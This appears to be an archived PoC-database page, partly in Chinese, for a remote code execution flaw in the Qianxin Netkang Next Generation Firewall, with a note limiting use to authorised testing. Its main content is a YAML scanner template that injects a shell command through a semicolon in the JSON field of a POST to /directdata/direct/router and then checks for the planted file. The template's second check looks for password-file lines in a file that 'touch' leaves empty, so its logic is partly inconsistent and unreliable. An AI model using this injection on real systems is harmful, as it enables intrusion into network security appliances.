---
title: 'qianxin-netkang-next-generation-firewall-rce: Qianxin Netkang Next Generation Firewall - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: 奇安信
product: qianxin-netkang-next-generation-firewall
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/qianxin-netkang-next-generation-firewall-rce.yaml
biupoc_url: https://poc.biu.life/ti/KUfKfReu78lo8DKXvAjvaW_zhinsPaGclMsQMeZLm3jN-yJzBRmTlMu8Ge-SNiZPuERm71B2VxueYX-KbWuvIp8AR3-WplUQWWpLIIXI5CheIRzbeDh84p48ZOX9ZT-uX4scdhx9joYysw
references:
- https://beaglesecurity.com/blog/vulnerability/qi-anxin-netkang-next-generation-firewall-rce.html
- https://s4e.io/tools/qianxin-netkang-next-generation-firewall-rce
- https://github.com/zhzyker/vulmap/blob/main/readme.us-en.md
- https://en.qianxin.com/product/detail/167
---

# qianxin-netkang-next-generation-firewall-rce: Qianxin Netkang Next Generation Firewall - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/KUfKfReu78lo8DKXvAjvaW_zhinsPaGclMsQMeZLm3jN-yJzBRmTlMu8Ge-SNiZPuERm71B2VxueYX-KbWuvIp8AR3-WplUQWWpLIIXI5CheIRzbeDh84p48ZOX9ZT-uX4scdhx9joYysw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：qianxin-netkang-next-generation-firewall
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Qi'anxin Netkang Next Generation Firewall is susceptible to remote code execution.

## PoC

```yaml
id: qianxin-netkang-next-generation-firewall-rce

info:
  name: Qianxin Netkang Next Generation Firewall - Remote Code Execution
  author: pikpikcu
  severity: critical
  description: |-
    Qi'anxin Netkang Next Generation Firewall is susceptible to remote code execution.
  reference:
    - https://mp.weixin.qq.com/s/wH5luLISE_G381W2ssv93g
  tags: qi-anxin,netkang,firewall,rce
  created: 2023/10/18

set:
  randstr: randomLowercase(20)
rules:
  r0:
    request:
      method: POST
      path: /directdata/direct/router
      body: |
        {"action":"SSLVPN_Resource","method":"deleteImage","data":[{"data":["/var/www/html/d.txt;touch /var/www/html/{{randstr}}.txt"]}],"type":"rpc","tid":17,"f8839p7rqtj":"="}
    expression: response.status == 200
  r1:
    request:
      method: GET
      path: /{{randstr}}.txt
    expression: response.status == 200 && "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_qianxin-netkang-next-generation-firewall-rce-qianxin-netkang-next-generation-firewall-remo.yaml`](../../pocs/2025/2025_qianxin-netkang-next-generation-firewall-rce-qianxin-netkang-next-generation-firewall-remo.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/qianxin-netkang-next-generation-firewall-rce.yaml
- https://beaglesecurity.com/blog/vulnerability/qi-anxin-netkang-next-generation-firewall-rce.html
- https://s4e.io/tools/qianxin-netkang-next-generation-firewall-rce
- https://github.com/zhzyker/vulmap/blob/main/readme.us-en.md
- https://en.qianxin.com/product/detail/167
